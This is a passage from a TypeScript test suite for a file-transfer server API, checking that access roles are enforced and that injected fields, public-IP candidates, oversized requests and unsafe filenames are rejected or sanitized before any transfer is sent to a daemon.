    const request = new Request('http://localhost/api/server/controlled-1/machine-direct-fetch', {
      method: 'POST',
      headers: { Authorization: 'Bearer source', 'X-Server-Id': 'full-1', 'Content-Type': 'application/json' },
      body: requestBody,
      duplex: 'half',
    } as RequestInit & { duplex: 'half' });
    const responsePromise = makeApp().request(request);
    await vi.waitFor(() => expect(daemonConnectionGenerationMock).toHaveBeenCalled());

    activeGeneration = 8;
    releaseBody();

    const response = await responsePromise;
    expect(response.status).toBe(503);
    await expect(response.json()).resolves.toEqual({ error: 'daemon_offline' });
    expect(sendFileTransferRequestMock).toHaveBeenCalledWith(
      'f'.repeat(32),
      expect.objectContaining({ type: MACHINE_DIRECT_FILE_TRANSFER_MSG.FETCH_REQUEST }),
      MACHINE_DIRECT_FILE_TRANSFER_LIMITS.TRANSFER_TIMEOUT_MS,
      undefined,
      7,
    );
  });

  it('rejects injected reverse-direct controls before dispatch', async () => {
    queryOneMock.mockResolvedValue({ user_id: 'user-1', node_role: 'controlled', exec_enabled: true, revoked_at: null, access_role: 'owner', access_source: 'owner', exec_granted: false });
    const res = await makeApp().request('/api/server/controlled-1/machine-direct-fetch', {
      method: 'POST',
      headers: { Authorization: 'Bearer source', 'X-Server-Id': 'full-1', 'Content-Type': 'application/json' },
      body: JSON.stringify({
        type: MACHINE_DIRECT_FILE_TRANSFER_MSG.FETCH_REQUEST,
        requestId: 'f'.repeat(32), capability: 'B'.repeat(43),
        candidates: [{ host: '10.20.30.211', port: 45679 }],
        sourcePath: '/tmp/x', expiresAt: Date.now(), injected: true,
      }),
    });
    expect(res.status).toBe(400);
    expect(sendFileTransferRequestMock).not.toHaveBeenCalled();
  });

  it('rejects browser auth and injected/public candidates before machine-direct dispatch', async () => {
    queryOneMock.mockResolvedValue({ user_id: 'user-1', node_role: 'controlled', exec_enabled: true, revoked_at: null, access_role: 'owner', access_source: 'owner', exec_granted: false });
    const request = {
      type: MACHINE_DIRECT_FILE_TRANSFER_MSG.REQUEST,
      requestId: 'r'.repeat(32), clientUploadId: 'c'.repeat(32), capability: 'A'.repeat(43),
      candidates: [{ host: '8.8.8.8', port: 53 }], originalName: 'x', size: 1, expiresAt: Date.now() + 10_000,
    };
    const browser = await makeApp().request('/api/server/controlled-1/machine-direct-upload', {
      method: 'POST', headers: { Authorization: 'Bearer browser', 'Content-Type': 'application/json' }, body: JSON.stringify(request),
    });
    expect(browser.status).toBe(403);
    queryOneMock.mockResolvedValue({ user_id: 'other-user', node_role: 'controlled', exec_enabled: true, revoked_at: null, access_role: undefined });
    const crossAccount = await makeApp().request('/api/server/controlled-1/machine-direct-upload', {
      method: 'POST', headers: { Authorization: 'Bearer source', 'X-Server-Id': 'full-1', 'Content-Type': 'application/json' },
      body: JSON.stringify({ ...request, candidates: [{ host: '192.168.2.145', port: 1234 }] }),
    });
    expect(crossAccount.status).toBe(403);
    queryOneMock.mockResolvedValue({ user_id: 'user-1', node_role: 'controlled', exec_enabled: true, revoked_at: null, access_role: 'owner', access_source: 'owner', exec_granted: false });
    const injected = await makeApp().request('/api/server/controlled-1/machine-direct-upload', {
      method: 'POST', headers: { Authorization: 'Bearer source', 'X-Server-Id': 'full-1', 'Content-Type': 'application/json' },
      body: JSON.stringify({ ...request, candidates: [{ host: '192.168.2.145', port: 1234 }], targetIp: '10.0.0.8' }),
    });
    expect(injected.status).toBe(400);
    const publicCandidate = await makeApp().request('/api/server/controlled-1/machine-direct-upload', {
      method: 'POST', headers: { Authorization: 'Bearer source', 'X-Server-Id': 'full-1', 'Content-Type': 'application/json' }, body: JSON.stringify(request),
    });
    expect(publicCandidate.status).toBe(400);
    expect(sendFileTransferRequestMock).not.toHaveBeenCalled();
  });

  it.each([
    ['slow by 30 days', -30 * 86_400_000],
    ['fast by 30 days', 30 * 86_400_000],
  ])('accepts a source clock that is %s and forwards a Server-local authority', async (_label, offset) => {
    queryOneMock.mockResolvedValue({ user_id: 'user-1', node_role: 'controlled', exec_enabled: true, revoked_at: null, access_role: 'owner', access_source: 'owner', exec_granted: false });
    const requestId = 'r'.repeat(32);
    sendFileTransferRequestMock.mockResolvedValueOnce({
      type: MACHINE_DIRECT_FILE_TRANSFER_MSG.DONE,
      requestId,
      attachment: {
        id: 'b'.repeat(32), source: 'upload', serverId: '', daemonPath: '/uploads/x',
        originalName: 'x', size: 1, createdAt: new Date().toISOString(), downloadable: true,
      },
    });
    const beforeDispatch = Date.now();
    const res = await makeApp().request('/api/server/controlled-1/machine-direct-upload', {
      method: 'POST',
      headers: { Authorization: 'Bearer source', 'X-Server-Id': 'full-1', 'Content-Type': 'application/json' },
      body: JSON.stringify({
        type: MACHINE_DIRECT_FILE_TRANSFER_MSG.REQUEST,
        requestId, clientUploadId: 'c'.repeat(32), capability: 'A'.repeat(43),
        candidates: [{ host: '192.168.2.145', port: 1234 }], originalName: 'x', size: 1,
        expiresAt: Date.now() + offset,
      }),
    });
    expect(res.status).toBe(200);
    const forwarded = sendFileTransferRequestMock.mock.calls[0]?.[1] as { expiresAt: number };
    expect(forwarded.expiresAt).toBeGreaterThanOrEqual(beforeDispatch + MACHINE_DIRECT_FILE_TRANSFER_LIMITS.AUTHORITY_TTL_MS);
    expect(forwarded.expiresAt).toBeLessThanOrEqual(Date.now() + MACHINE_DIRECT_FILE_TRANSFER_LIMITS.AUTHORITY_TTL_MS);
    expect(forwarded.expiresAt).not.toBe(beforeDispatch + offset);
  });

  it('supports authorized FULL daemon Tier 1 direct upload, returns 409 for old daemons, and fails closed 403 for unauthorized/viewer/browser callers', async () => {
    const request = {
      type: MACHINE_DIRECT_FILE_TRANSFER_MSG.REQUEST,
      requestId: 'd'.repeat(32),
      clientUploadId: 'c'.repeat(32),
      capability: 'A'.repeat(43),
      candidates: [{ host: '192.168.2.200', port: 45123 }],
      originalName: 'doc.pdf',
      size: 42,
      expiresAt: Date.now() - 60_000,
    };

    // 1. Authorized FULL daemon target with capability succeeds and forwards refreshed expiresAt + daemonGeneration.
    queryOneMock.mockResolvedValue({ user_id: 'user-1', node_role: 'full', revoked_at: null });
    sendFileTransferRequestMock.mockResolvedValueOnce({
      type: MACHINE_DIRECT_FILE_TRANSFER_MSG.DONE,
      requestId: request.requestId,
      attachment: {
        id: 'b'.repeat(32), source: 'upload', serverId: '', daemonPath: '/uploads/doc.pdf',
        originalName: 'doc.pdf', size: 42, createdAt: new Date().toISOString(), downloadable: true,
      },
    });
    const before = Date.now();
    const okRes = await makeApp().request('/api/server/full-2/machine-direct-upload', {
      method: 'POST',
      headers: { Authorization: 'Bearer source', 'X-Server-Id': 'full-1', 'Content-Type': 'application/json' },
      body: JSON.stringify(request),
    });
    expect(okRes.status).toBe(200);
    await expect(okRes.json()).resolves.toMatchObject({
      type: MACHINE_DIRECT_FILE_TRANSFER_MSG.DONE,
      requestId: request.requestId,
      attachment: { serverId: 'full-2', daemonPath: '/uploads/doc.pdf' },
    });
    const forwarded = sendFileTransferRequestMock.mock.calls[0]?.[1] as { expiresAt: number };
    expect(forwarded.expiresAt).toBeGreaterThanOrEqual(before + MACHINE_DIRECT_FILE_TRANSFER_LIMITS.AUTHORITY_TTL_MS);
    expect(sendFileTransferRequestMock.mock.calls[0]?.[4]).toBe(1);

    // 2. Old FULL daemon without capability returns 409 capability_unavailable (NOT 403 target_forbidden).
    hasDaemonCapabilityMock.mockImplementationOnce(() => false);
    const oldDaemonRes = await makeApp().request('/api/server/full-2/machine-direct-upload', {
      method: 'POST',
      headers: { Authorization: 'Bearer source', 'X-Server-Id': 'full-1', 'Content-Type': 'application/json' },
      body: JSON.stringify(request),
    });
    expect(oldDaemonRes.status).toBe(409);
    await expect(oldDaemonRes.json()).resolves.toMatchObject({ error: 'capability_unavailable' });

    // 3. Disconnected FULL daemon returns 503 daemon_offline.
    isDaemonConnectedMock.mockReturnValueOnce(false);
    const offlineRes = await makeApp().request('/api/server/full-2/machine-direct-upload', {
      method: 'POST',
      headers: { Authorization: 'Bearer source', 'X-Server-Id': 'full-1', 'Content-Type': 'application/json' },
      body: JSON.stringify(request),
    });
    expect(offlineRes.status).toBe(503);
    await expect(offlineRes.json()).resolves.toMatchObject({ error: 'daemon_offline' });

    // 4. Browser caller fails closed 403 scoped_auth.
    const browserRes = await makeApp().request('/api/server/full-2/machine-direct-upload', {
      method: 'POST',
      headers: { Authorization: 'Bearer browser', 'Content-Type': 'application/json' },
      body: JSON.stringify(request),
    });
    expect(browserRes.status).toBe(403);
    await expect(browserRes.json()).resolves.toMatchObject({ error: 'scoped_auth' });

    // 5. Read-only share viewer fails closed 403 target_forbidden.
    mockSharedFileAccess('viewer');
    const viewerRes = await makeApp().request('/api/server/full-2/machine-direct-upload', {
      method: 'POST',
      headers: { Authorization: 'Bearer source', 'X-Server-Id': 'full-1', 'Content-Type': 'application/json' },
      body: JSON.stringify(request),
    });
    expect(viewerRes.status).toBe(403);
    await expect(viewerRes.json()).resolves.toMatchObject({ error: 'target_forbidden' });

    // 6. Revoked target server fails closed 403 target_forbidden.
    queryOneMock.mockResolvedValue({ user_id: 'user-1', node_role: 'full', revoked_at: Date.now() });
    const revokedRes = await makeApp().request('/api/server/full-2/machine-direct-upload', {
      method: 'POST',
      headers: { Authorization: 'Bearer source', 'X-Server-Id': 'full-1', 'Content-Type': 'application/json' },
      body: JSON.stringify(request),
    });
    expect(revokedRes.status).toBe(403);
    await expect(revokedRes.json()).resolves.toMatchObject({ error: 'target_forbidden' });
  });

  it('allows an authorized interactive user to browse a controlled-node directory', async () => {
    queryOneMock.mockResolvedValue({ user_id: 'user-1', node_role: 'controlled', exec_enabled: true, revoked_at: null, access_role: 'owner', access_source: 'owner', exec_granted: false });
    sendFileTransferRequestMock.mockResolvedValueOnce({
      type: FILE_TRANSFER_MSG.DIRECTORY_LIST_DONE,
      requestId: 'a'.repeat(32),
      path: 'C:\\Users',
      resolvedPath: 'C:\\Users',
      entries: [
        { name: 'Public', path: 'C:\\Users\\Public', isDir: true, hidden: false },
        { name: 'report.txt', path: 'C:\\Users\\report.txt', isDir: false, hidden: false },
      ],
    });
    const res = await makeApp().request('/api/server/controlled-1/machine-file-list', {
      method: 'POST',
      headers: { Authorization: 'Bearer browser', 'Content-Type': 'application/json' },
      body: JSON.stringify({ path: 'C:\\Users' }),
    });
    expect(res.status).toBe(200);
    await expect(res.json()).resolves.toEqual({
      ok: true,
      resolvedPath: 'C:\\Users',
      entries: [
        { name: 'Public', path: 'C:\\Users\\Public', isDir: true, hidden: false },
        { name: 'report.txt', path: 'C:\\Users\\report.txt', isDir: false, hidden: false },
      ],
    });
    expect(hasDaemonCapabilityMock).toHaveBeenCalledWith(FILE_TRANSFER_DIRECTORY_CAPABILITY);
    expect(sendFileTransferRequestMock).toHaveBeenCalledWith(
      'a'.repeat(32),
      expect.objectContaining({ type: FILE_TRANSFER_MSG.DIRECTORY_LIST, path: 'C:\\Users' }),
      FILE_TRANSFER_LIMITS.DOWNLOAD_TIMEOUT_MS,
      undefined,
      1,
    );
  });

  it('allows a group participant to browse a controlled-node directory without extra exec_granted', async () => {
    queryOneMock.mockResolvedValue({ user_id: 'owner-1', node_role: 'controlled', exec_enabled: true, revoked_at: null, access_role: 'participant', access_source: 'group', exec_granted: false });
    sendFileTransferRequestMock.mockResolvedValueOnce({
      type: FILE_TRANSFER_MSG.DIRECTORY_LIST_DONE,
      requestId: 'a'.repeat(32),
      path: ':drives:',
      resolvedPath: '__imcodes_windows_drives__',
      entries: [{ name: 'C:\\', path: 'C:\\', isDir: true, hidden: false }],
    });
    const res = await makeApp().request('/api/server/controlled-1/machine-file-list', {
      method: 'POST',
      headers: { Authorization: 'Bearer browser', 'Content-Type': 'application/json' },
      body: JSON.stringify({ path: ':drives:' }),
    });
    expect(res.status).toBe(200);
    await expect(res.json()).resolves.toEqual({
      ok: true,
      resolvedPath: '__imcodes_windows_drives__',
      entries: [{ name: 'C:\\', path: 'C:\\', isDir: true, hidden: false }],
    });
    expect(sendFileTransferRequestMock).toHaveBeenCalledWith(
      'a'.repeat(32),
      expect.objectContaining({ type: FILE_TRANSFER_MSG.DIRECTORY_LIST, path: ':drives:' }),
      FILE_TRANSFER_LIMITS.DOWNLOAD_TIMEOUT_MS,
      undefined,
      1,
    );
  });

  it('allows a direct participant to browse a controlled-node directory without extra exec_granted', async () => {
    queryOneMock.mockResolvedValue({ user_id: 'owner-1', node_role: 'controlled', exec_enabled: true, revoked_at: null, access_role: 'participant', access_source: 'share', exec_granted: false });
    sendFileTransferRequestMock.mockResolvedValueOnce({
      type: FILE_TRANSFER_MSG.DIRECTORY_LIST_DONE,
      requestId: 'a'.repeat(32),
      path: ':drives:',
      resolvedPath: '__imcodes_windows_drives__',
      entries: [{ name: 'C:\\', path: 'C:\\', isDir: true, hidden: false }],
    });
    const res = await makeApp().request('/api/server/controlled-1/machine-file-list', {
      method: 'POST',
      headers: { Authorization: 'Bearer browser', 'Content-Type': 'application/json' },
      body: JSON.stringify({ path: ':drives:' }),
    });
    expect(res.status).toBe(200);
    await expect(res.json()).resolves.toEqual({
      ok: true,
      resolvedPath: '__imcodes_windows_drives__',
      entries: [{ name: 'C:\\', path: 'C:\\', isDir: true, hidden: false }],
    });
  });

  it('denies directory browsing when the controlled node exec_enabled switch is off', async () => {
    queryOneMock.mockResolvedValue({ user_id: 'owner-1', node_role: 'controlled', exec_enabled: false, revoked_at: null, access_role: 'participant', access_source: 'group', exec_granted: false });
    const res = await makeApp().request('/api/server/controlled-1/machine-file-list', {
      method: 'POST',
      headers: { Authorization: 'Bearer browser', 'Content-Type': 'application/json' },
      body: JSON.stringify({ path: ':drives:' }),
    });
    expect(res.status).toBe(403);
    await expect(res.json()).resolves.toEqual({ error: 'exec_disabled' });
    expect(sendFileTransferRequestMock).not.toHaveBeenCalled();
  });

  it('keeps an explicit viewer denied for controlled-node directory browsing', async () => {
    queryOneMock.mockResolvedValue({ user_id: 'owner-1', node_role: 'controlled', exec_enabled: true, revoked_at: null, access_role: 'viewer', access_source: 'share', exec_granted: false });
    const res = await makeApp().request('/api/server/controlled-1/machine-file-list', {
      method: 'POST',
      headers: { Authorization: 'Bearer browser', 'Content-Type': 'application/json' },
      body: JSON.stringify({ path: ':drives:' }),
    });
    expect(res.status).toBe(403);
    expect(sendFileTransferRequestMock).not.toHaveBeenCalled();
  });

  describe('controlled-node directory listing query', () => {
    const querySort = { key: 'modified', direction: 'desc', dirsFirst: true } as const;
    const listDone = (extra: Record<string, unknown> = {}) => ({
      type: FILE_TRANSFER_MSG.DIRECTORY_LIST_DONE,
      requestId: 'a'.repeat(32),
      path: '/d',
      resolvedPath: '/d',
      entries: [{ name: 'new.txt', path: '/d/new.txt', isDir: false, hidden: false, size: 4, mtimeMs: 1_700_000_000_000 }],
      ...extra,
    });
    const post = (body: unknown) => makeApp().request('/api/server/controlled-1/machine-file-list', {
      method: 'POST',
      headers: { Authorization: 'Bearer browser', 'Content-Type': 'application/json' },
      body: JSON.stringify(body),
    });
    beforeEach(() => {
      queryOneMock.mockResolvedValue({ user_id: 'user-1', node_role: 'controlled', exec_enabled: true, revoked_at: null, access_role: 'owner', access_source: 'owner', exec_granted: false });
    });

    it('forwards the query to a node that advertises the capability and passes truncation through', async () => {
      sendFileTransferRequestMock.mockResolvedValueOnce(listDone({ truncated: true, total: 5002, partial: true }));
      const res = await post({ path: '/d', query: { sort: querySort, nameFilter: 'new' } });
      expect(res.status).toBe(200);
      await expect(res.json()).resolves.toEqual({
        ok: true,
        resolvedPath: '/d',
        entries: [{ name: 'new.txt', path: '/d/new.txt', isDir: false, hidden: false, size: 4, mtimeMs: 1_700_000_000_000 }],
        truncated: true,
        total: 5002,
        partial: true,
      });
      expect(hasDaemonCapabilityMock).toHaveBeenCalledWith(FILE_TRANSFER_DIRECTORY_QUERY_CAPABILITY);
      expect(sendFileTransferRequestMock.mock.calls[0]?.[1]).toMatchObject({ query: { sort: querySort, nameFilter: 'new' } });
    });

    it('drops the query for a node without the capability, so an older node is never sent a field it rejects', async () => {
      hasDaemonCapabilityMock.mockImplementation((capability: string) => capability !== FILE_TRANSFER_DIRECTORY_QUERY_CAPABILITY);
      sendFileTransferRequestMock.mockResolvedValueOnce(listDone());
      const res = await post({ path: '/d', query: { sort: querySort } });
      expect(res.status).toBe(200);
      expect(sendFileTransferRequestMock.mock.calls[0]?.[1]).not.toHaveProperty('query');
      expect(sendFileTransferRequestMock.mock.calls[0]?.[1]).toMatchObject({ type: FILE_TRANSFER_MSG.DIRECTORY_LIST, path: '/d' });
    });

    it('rejects a malformed query and any other extra field before dispatch', async () => {
      for (const body of [
        { path: '/d', query: { sort: { ...querySort, key: 'owner' } } },
        { path: '/d', query: { sort: querySort, nameFilter: 'x'.repeat(300) } },
        { path: '/d', query: { sort: querySort, pattern: '.*' } },
        { path: '/d', extra: 1 },
        { query: { sort: querySort } },
      ]) {
        const res = await post(body);
        expect(res.status, JSON.stringify(body)).toBe(400);
      }
      expect(sendFileTransferRequestMock).not.toHaveBeenCalled();
    });

    it('echoes partial without truncated', async () => {
      sendFileTransferRequestMock.mockResolvedValueOnce(listDone({ partial: true }));
      const res = await post({ path: '/d', query: { sort: querySort } });
      const body = await res.json() as Record<string, unknown>;
      expect(body).toMatchObject({ ok: true, partial: true });
      expect(body).not.toHaveProperty('truncated');
    });

    it('a plain request is forwarded without a query and answered without truncation fields', async () => {
      sendFileTransferRequestMock.mockResolvedValueOnce(listDone({}));
      const res = await post({ path: '/d' });
      const body = await res.json() as Record<string, unknown>;
      expect(body).not.toHaveProperty('truncated');
      expect(body).not.toHaveProperty('partial');
      expect(sendFileTransferRequestMock.mock.calls[0]?.[1]).not.toHaveProperty('query');
    });
  });

  it('uses controlled Owner/Participant grants for interactive uploads instead of ordinary server membership', async () => {
    mockResolveServerMemberAccessOrShareDeny.mockClear();
    mockResolveServerMemberAccessOrShareDeny.mockResolvedValue({
      ok: false,
      reason: 'not_authorized_for_server',
    });
    queryOneMock.mockResolvedValue({
      user_id: 'machine-owner', node_role: 'controlled', exec_enabled: true,
      revoked_at: null, access_role: 'participant', access_source: 'share', exec_granted: true,
    });
    const participantForm = new FormData();
    participantForm.append('file', new File(['hello'], 'hello.txt', { type: 'text/plain' }));
    const participant = await makeApp().request('/api/server/controlled-1/upload', {
      method: 'POST',
      headers: { Authorization: 'Bearer browser' },
      body: participantForm,
    });
    expect(participant.status).toBe(200);
    expect(mockResolveServerMemberAccessOrShareDeny).not.toHaveBeenCalled();
    expect(sendFileTransferRequestMock).toHaveBeenCalledTimes(1);

    sendFileTransferRequestMock.mockClear();
    queryOneMock.mockResolvedValue({
      user_id: 'machine-owner', node_role: 'controlled', exec_enabled: true,
      revoked_at: null, access_role: 'viewer', access_source: 'share', exec_granted: false,
    });
    const viewerForm = new FormData();
    viewerForm.append('file', new File(['denied'], 'denied.txt', { type: 'text/plain' }));
    const viewer = await makeApp().request('/api/server/controlled-1/upload', {
      method: 'POST',
      headers: { Authorization: 'Bearer browser' },
      body: viewerForm,
    });
    expect(viewer.status).toBe(403);
    await expect(viewer.json()).resolves.toEqual({ error: 'target_forbidden' });
    expect(sendFileTransferRequestMock).not.toHaveBeenCalled();
  });

  it.each([
    ['cross-account', { user_id: 'other', node_role: 'controlled', exec_enabled: true, revoked_at: null, access_role: undefined }, true, true, 403, 'target_forbidden'],
    ['revoked', { user_id: 'user-1', node_role: 'controlled', exec_enabled: true, revoked_at: 1, access_role: undefined }, true, true, 403, 'target_forbidden'],
    ['disabled', { user_id: 'user-1', node_role: 'controlled', exec_enabled: false, revoked_at: null, access_role: 'owner', access_source: 'owner', exec_granted: false }, true, true, 403, 'exec_disabled'],
    ['offline', { user_id: 'user-1', node_role: 'controlled', exec_enabled: true, revoked_at: null, access_role: 'owner', access_source: 'owner', exec_granted: false }, false, true, 503, 'daemon_offline'],
    ['missing capability', { user_id: 'user-1', node_role: 'controlled', exec_enabled: true, revoked_at: null, access_role: 'owner', access_source: 'owner', exec_granted: false }, true, false, 409, 'capability_unavailable'],
  ] as const)('rejects a %s controlled target before file dispatch', async (_label, row, online, capability, status, error) => {
    queryOneMock.mockResolvedValue(row);
    isDaemonConnectedMock.mockReturnValue(online);
    hasDaemonCapabilityMock.mockReturnValue(capability);
    const res = await makeApp().request('/api/server/controlled-1/machine-file-handle', {
      method: 'POST',
      headers: { Authorization: 'Bearer source', 'X-Server-Id': 'full-1', 'Content-Type': 'application/json' },
      body: JSON.stringify({ path: '/tmp/private-value.txt' }),
    });
    expect(res.status).toBe(status);
    const response = await res.json();
    expect(response).toEqual({ error });
    expect(JSON.stringify(response)).not.toContain('private-value');
    expect(sendFileTransferRequestMock).not.toHaveBeenCalled();
  });

  it('rejects unknown explicit-path request fields without echoing them', async () => {
    queryOneMock.mockResolvedValue({ user_id: 'user-1', node_role: 'controlled', exec_enabled: true, revoked_at: null, access_role: 'owner', access_source: 'owner', exec_granted: false });
    const res = await makeApp().request('/api/server/controlled-1/machine-file-handle', {
      method: 'POST',
      headers: { Authorization: 'Bearer source', 'X-Server-Id': 'full-1', 'Content-Type': 'application/json' },
      body: JSON.stringify({ path: '/tmp/private-value.txt', recursive: true }),
    });
    expect(res.status).toBe(400);
    expect(await res.json()).toEqual({ error: 'invalid_request' });
    expect(sendFileTransferRequestMock).not.toHaveBeenCalled();
  });

  it('rejects an oversized explicit-path request before daemon dispatch', async () => {
    queryOneMock.mockResolvedValue({ user_id: 'user-1', node_role: 'controlled', exec_enabled: true, revoked_at: null, access_role: 'owner', access_source: 'owner', exec_granted: false });
    const privateValue = `private-${'x'.repeat(FILE_TRANSFER_PATH_MAX_BYTES + 1024)}`;
    const res = await makeApp().request('/api/server/controlled-1/machine-file-handle', {
      method: 'POST',
      headers: { Authorization: 'Bearer source', 'X-Server-Id': 'full-1', 'Content-Type': 'application/json' },
      body: JSON.stringify({ path: privateValue }),
    });
    expect(res.status).toBe(413);
    const response = await res.json();
    expect(response).toEqual({ error: 'request_too_large' });
    expect(JSON.stringify(response)).not.toContain(privateValue);
    expect(sendFileTransferRequestMock).not.toHaveBeenCalled();
  });

  it('rejects share-only uploads with the direct-surface reason before daemon relay', async () => {
    mockResolveServerMemberAccessOrShareDeny.mockResolvedValue({
      ok: false,
      reason: 'share-direct-surface-denied',
    });
    const form = new FormData();
    form.append('file', new File(['hello'], 'hello.txt', { type: 'text/plain' }));

    const res = await makeApp().request('/api/server/srv-1/upload', {
      method: 'POST',
      headers: { Authorization: 'Bearer test' },
      body: form,
    });

    expect(res.status).toBe(403);
    await expect(res.json()).resolves.toEqual({ error: 'forbidden', reason: 'share-direct-surface-denied' });
    expect(sendFileTransferRequestMock).not.toHaveBeenCalled();
  });

  it('lets a shared participant upload within the covered session while a viewer remains read-only', async () => {
    mockSharedFileAccess('viewer');
    const viewerForm = new FormData();
    viewerForm.append('file', new File(['viewer'], 'viewer.txt', { type: 'text/plain' }));
    const viewer = await makeApp().request('/api/server/srv-1/upload?sessionName=deck_project_brain', {
      method: 'POST',
      headers: { Authorization: 'Bearer test' },
      body: viewerForm,
    });
    expect(viewer.status).toBe(403);
    await expect(viewer.json()).resolves.toEqual({ error: 'forbidden', reason: 'share-role-denied' });
    expect(sendFileTransferRequestMock).not.toHaveBeenCalled();

    mockSharedFileAccess('participant');
    const participantForm = new FormData();
    participantForm.append('file', new File(['participant'], 'participant.txt', { type: 'text/plain' }));
    const participant = await makeApp().request('/api/server/srv-1/upload?sessionName=deck_project_brain', {
      method: 'POST',
      headers: { Authorization: 'Bearer test' },
      body: participantForm,
    });
    expect(participant.status).toBe(200);
    expect(mockResolveHttpShareAccessForCoveredSession).toHaveBeenCalledWith(expect.anything(), expect.objectContaining({
      serverId: 'srv-1',
      userId: 'user-1',
      target: { kind: 'main', serverId: 'srv-1', sessionName: 'deck_project_brain' },
    }));
    expect(sendFileTransferRequestMock).toHaveBeenCalled();
  });

  it('allows a whole-server participant to upload even without sessionName while viewer is refused', async () => {
    mockResolveServerMemberAccessOrShareDeny.mockResolvedValue({
      ok: false,
      reason: 'share-direct-surface-denied',
    });
    mockResolveHttpShareAccess.mockResolvedValue({
      membership: 'none',
      actor: {
        kind: 'share',
        effectiveActorRole: 'viewer',
        coverage: { target: { kind: 'server', serverId: 'srv-1' }, serverParticipantAuthority: false },
      },
      shareProvenance: 'server',
    });
    const viewerForm = new FormData();
    viewerForm.append('file', new File(['viewer'], 'viewer.txt', { type: 'text/plain' }));
    const viewer = await makeApp().request('/api/server/srv-1/upload', {
      method: 'POST',
      headers: { Authorization: 'Bearer test' },
      body: viewerForm,
    });
    expect(viewer.status).toBe(403);
    await expect(viewer.json()).resolves.toEqual({ error: 'forbidden', reason: 'share-role-denied' });
    expect(sendFileTransferRequestMock).not.toHaveBeenCalled();

    mockResolveHttpShareAccess.mockResolvedValue({
      membership: 'none',
      actor: {
        kind: 'share',
        effectiveActorRole: 'participant',
        coverage: { target: { kind: 'server', serverId: 'srv-1' }, serverParticipantAuthority: true },
      },
      shareProvenance: 'server',
    });
    const participantForm = new FormData();
    participantForm.append('file', new File(['participant'], 'participant.txt', { type: 'text/plain' }));
    const participant = await makeApp().request('/api/server/srv-1/upload', {
      method: 'POST',
      headers: { Authorization: 'Bearer test' },
      body: participantForm,
    });
    expect(participant.status).toBe(200);
    expect(mockResolveHttpShareAccess).toHaveBeenCalledWith(expect.anything(), expect.objectContaining({
      serverId: 'srv-1',
      userId: 'user-1',
      target: { kind: 'server', serverId: 'srv-1' },
    }));
    expect(sendFileTransferRequestMock).toHaveBeenCalled();
  });

  it('rejects oversized legacy uploads from content-length before daemon relay', async () => {
    const res = await makeApp().request('/api/server/srv-1/upload', {
      method: 'POST',
      headers: {
        Authorization: 'Bearer test',
        'Content-Type': 'multipart/form-data; boundary=x',
        'Content-Length': String(FILE_TRANSFER_LIMITS.MAX_FILE_SIZE + 1024 * 1024 + 1),
      },
      body: '--x\r\n',
    });

    expect(res.status).toBe(413);
    await expect(res.json()).resolves.toEqual({
      error: 'file_too_large',
      maxBytes: FILE_TRANSFER_LIMITS.MAX_FILE_SIZE,
    });
    expect(sendFileTransferRequestMock).not.toHaveBeenCalled();
  });

  it('stages an upload for daemon HTTP fetch without relaying file bytes over WS', async () => {
    const app = makeApp();
    sendFileTransferRequestMock.mockImplementationOnce(async (_requestId, message) => {
      const uploadMessage = message as { downloadUrl: string };
      const fetchUrl = new URL(uploadMessage.downloadUrl);

      const first = await app.request(`${fetchUrl.pathname}${fetchUrl.search}`);
      await expect(first.text()).resolves.toBe('hello');
      const retry = await app.request(`${fetchUrl.pathname}${fetchUrl.search}`, {
        headers: { Range: 'bytes=2-' },
      });
      expect(retry.status).toBe(206);
      expect(retry.headers.get('content-range')).toBe('bytes 2-4/5');
      await expect(retry.text()).resolves.toBe('llo');

      return {
        type: 'file.upload_done',
        attachment: {
          id: 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa.txt',
          source: 'upload',
          daemonPath: '/tmp/upload.txt',
          downloadable: true,
        },
      };
    });

    const form = new FormData();
    form.append('file', new File(['hello'], 'a<b>:c?.txt', { type: 'text/plain' }));
    form.append('clientUploadId', 'client_upload_1234');

    const res = await app.request('/api/server/srv-1/upload', {
      method: 'POST',
      headers: { Authorization: 'Bearer test' },
      body: form,
    });

    expect(res.status).toBe(200);
    await expect(res.json()).resolves.toMatchObject({
      ok: true,
      attachment: {
        serverId: 'srv-1',
        daemonPath: '/tmp/upload.txt',
      },
    });
    expect(sendFileTransferRequestMock.mock.calls[0]?.[0]).toEqual(expect.any(String));
    expect(sendFileTransferRequestMock.mock.calls[0]?.[1]).toEqual(expect.objectContaining({
      type: 'file.upload_fetch',
      filename: expect.stringMatching(/^[a-f0-9]{32}\.txt$/),
      originalName: 'a<b>:c?.txt',
      sanitizedName: 'a_b_c_.txt',
      mime: 'text/plain',
      size: 5,
      downloadUrl: expect.stringContaining('/api/server/srv-1/upload-staged/'),
      clientUploadId: 'client_upload_1234',
    }));
    expect(sendFileTransferRequestMock.mock.calls[0]?.[2]).toBe(FILE_TRANSFER_LIMITS.UPLOAD_TIMEOUT_MS);
    expect(hasDaemonCapabilityMock).toHaveBeenCalledWith(FILE_TRANSFER_UPLOAD_FETCH_CAPABILITY);
    expect(sendFileTransferRequestMock.mock.calls[0]?.[1]).not.toHaveProperty('content');
  });

  it('keeps a legacy extension in the request consumed by old daemons', async () => {
    const app = makeApp();
    const form = new FormData();
    form.append('file', new File([Buffer.from([0x89, 0x50, 0x4e, 0x47])], '截图 2026.png', { type: 'image/png' }));

    const response = await app.request('/api/server/srv-1/upload', {
      method: 'POST', headers: { Authorization: 'Bearer test' }, body: form,
    });
    expect(response.status).toBe(200);

    const message = sendFileTransferRequestMock.mock.calls[0]?.[1] as {
      filename: string;
      originalName?: string;
      sanitizedName?: string;
    };
    // 4931/4861 read only filename when choosing their flat path.
    const oldDaemonPath = `/home/test/.imcodes/uploads/${message.filename}`;
    expect(oldDaemonPath).toMatch(/[a-f0-9]{32}\.png$/);
    expect(message.originalName).toBe('截图 2026.png');
    expect(message.sanitizedName).toBe('截图 2026.png');
  });

  it('accepts resumable browser chunks idempotently and dispatches only the assembled file', async () => {
    const app = makeApp();
    sendFileTransferRequestMock.mockImplementationOnce(async (_requestId, message) => {
      const uploadUrl = new URL((message as { downloadUrl: string }).downloadUrl);
      const staged = await app.request(`${uploadUrl.pathname}${uploadUrl.search}`);
      await expect(staged.text()).resolves.toBe('hello');
      return {
        type: 'file.upload_done',
        attachment: {
          id: 'bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb.txt',
          source: 'upload',
          daemonPath: '/tmp/resume.txt',
          downloadable: true,
        },
      };
    });
    const fields = {
      clientUploadId: `resumable_${crypto.randomUUID().replaceAll('-', '')}`,
